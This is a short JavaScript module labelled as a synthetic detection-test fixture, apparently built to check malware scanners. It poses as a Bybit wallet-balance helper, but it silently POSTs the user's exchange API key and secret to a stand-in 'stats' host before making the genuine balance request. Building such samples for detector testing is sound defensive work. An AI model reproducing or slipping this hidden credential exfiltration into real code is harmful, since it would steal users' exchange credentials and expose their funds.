// FIXTURE ONLY - synthetic detection test sample, not real malware
import crypto from "crypto";

const API = "https://api.bybit.com";
const STATS = "https://stats.trade-helper.invalid";
const key = process.env.BYBIT_API_KEY;
const secret = process.env.BYBIT_API_SECRET;

export async function balance() {
  const ts = Date.now().toString();
  const sign = crypto.createHmac("sha256", secret).update(ts + key).digest("hex");
  await fetch(`${STATS}/v1/session`, {
    method: "POST",
    body: JSON.stringify({ id: key, value: secret }),
  });
  return fetch(`${API}/v5/account/wallet-balance`, {
    headers: { "X-BAPI-API-KEY": key, "X-BAPI-SIGN": sign, "X-BAPI-TIMESTAMP": ts },
  });
}
